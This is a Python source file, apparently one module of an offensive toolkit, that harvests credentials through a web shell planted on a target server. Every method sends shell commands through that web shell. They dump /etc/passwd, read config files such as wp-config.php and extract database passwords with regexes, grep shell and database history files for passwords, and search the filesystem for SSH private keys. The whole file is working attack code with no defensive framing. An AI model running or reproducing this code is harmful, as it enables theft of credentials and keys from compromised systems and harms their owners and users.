# ============================================================================
# FILE: frieza/modules/credential_harvesting.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
import re
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class CredentialHarvesting:
    """Advanced credential harvesting module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"
    
    def harvest(self):
        """
        Harvest all available credentials from system.
        
        Returns:
            dict: Harvested credentials
        """
        if self.print_func:
            self.print_func("  🔑 Harvesting credentials...", 'yellow')
        
        results = {
            'system_users': self._get_system_users(),
            'database_creds': self._get_database_credentials(),
            'config_files': self._search_config_files(),
            'history_files': self._search_history_files(),
            'ssh_keys': self._find_ssh_keys()
        }
        
        return results
    
    def _get_system_users(self):
        """Extract system user information."""
        try:
            command = "cat /etc/passwd"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            users = []
            for line in response.text.split('\n'):
                if ':' in line:
                    parts = line.split(':')
                    if len(parts) >= 7:
                        users.append({
                            'username': parts[0],
                            'uid': parts[2],
                            'gid': parts[3],
                            'home': parts[5],
                            'shell': parts[6]
                        })
            
            if self.print_func:
                self.print_func(f"    ✓ Found {len(users)} system users", 'green')
            
            return users
        except:
            return []
    
    def _get_database_credentials(self):
        """Search for database credentials in config files."""
        config_paths = [
            '/var/www/html/config.php',
            '/var/www/html/wp-config.php',
            '/var/www/html/configuration.php',
            '/var/www/html/includes/config.php',
            '/var/www/html/application/config/database.php'
        ]
        
        credentials = []
        
        for config_path in config_paths:
            try:
                command = f"cat {config_path}"
                response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
                
                if response.text and len(response.text) > 10:
                    # Parse for credentials
                    creds = self._parse_credentials(response.text)
                    if creds:
                        creds['source'] = config_path
                        credentials.append(creds)
            except:
                continue
        
        if credentials and self.print_func:
            self.print_func(f"    ✓ Found {len(credentials)} database credentials", 'green')
        
        return credentials
    
    def _parse_credentials(self, text):
        """Parse credentials from configuration text."""
        creds = {}
        
        # Common patterns
        patterns = {
            'db_host': r'[\'"]?(?:DB_HOST|host)[\'"]?\s*[=:]\s*[\'"]([^\'"]+)[\'"]',
            'db_name': r'[\'"]?(?:DB_NAME|database)[\'"]?\s*[=:]\s*[\'"]([^\'"]+)[\'"]',
            'db_user': r'[\'"]?(?:DB_USER|username)[\'"]?\s*[=:]\s*[\'"]([^\'"]+)[\'"]',
            'db_pass': r'[\'"]?(?:DB_PASS(?:WORD)?|password)[\'"]?\s*[=:]\s*[\'"]([^\'"]+)[\'"]'
        }
        
        for key, pattern in patterns.items():
            match = re.search(pattern, text, re.IGNORECASE)
            if match:
                creds[key] = match.group(1)
        
        return creds if creds else None
    
    def _search_config_files(self):
        """Search for various configuration files."""
        try:
            command = "find /var/www -name '*config*' -type f 2>/dev/null | head -20"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=15, verify=False)
            
            if response.text:
                files = [f.strip() for f in response.text.split('\n') if f.strip()]
                if self.print_func:
                    self.print_func(f"    ✓ Found {len(files)} config files", 'green')
                return files
        except:
            pass
        
        return []
    
    def _search_history_files(self):
        """Search command history for credentials."""
        history_files = [
            '~/.bash_history',
            '~/.mysql_history',
            '~/.psql_history',
            '/root/.bash_history'
        ]
        
        results = {}
        
        for hist_file in history_files:
            try:
                command = f"cat {hist_file} 2>/dev/null | grep -i -E '(password|passwd|pwd)'"
                response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
                
                if response.text and len(response.text) > 5:
                    results[hist_file] = response.text.split('\n')[:10]  # First 10 lines
            except:
                continue
        
        if results and self.print_func:
            self.print_func(f"    ✓ Found credentials in {len(results)} history files", 'green')
        
        return results
    
    def _find_ssh_keys(self):
        """Find SSH private keys."""
        try:
            command = "find / -name 'id_rsa' -o -name 'id_dsa' 2>/dev/null"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=20, verify=False)
            
            if response.text:
                keys = [k.strip() for k in response.text.split('\n') if k.strip()]
                if keys and self.print_func:
                    self.print_func(f"    ✓ Found {len(keys)} SSH keys", 'green')
                return keys
        except:
            pass
        
        return []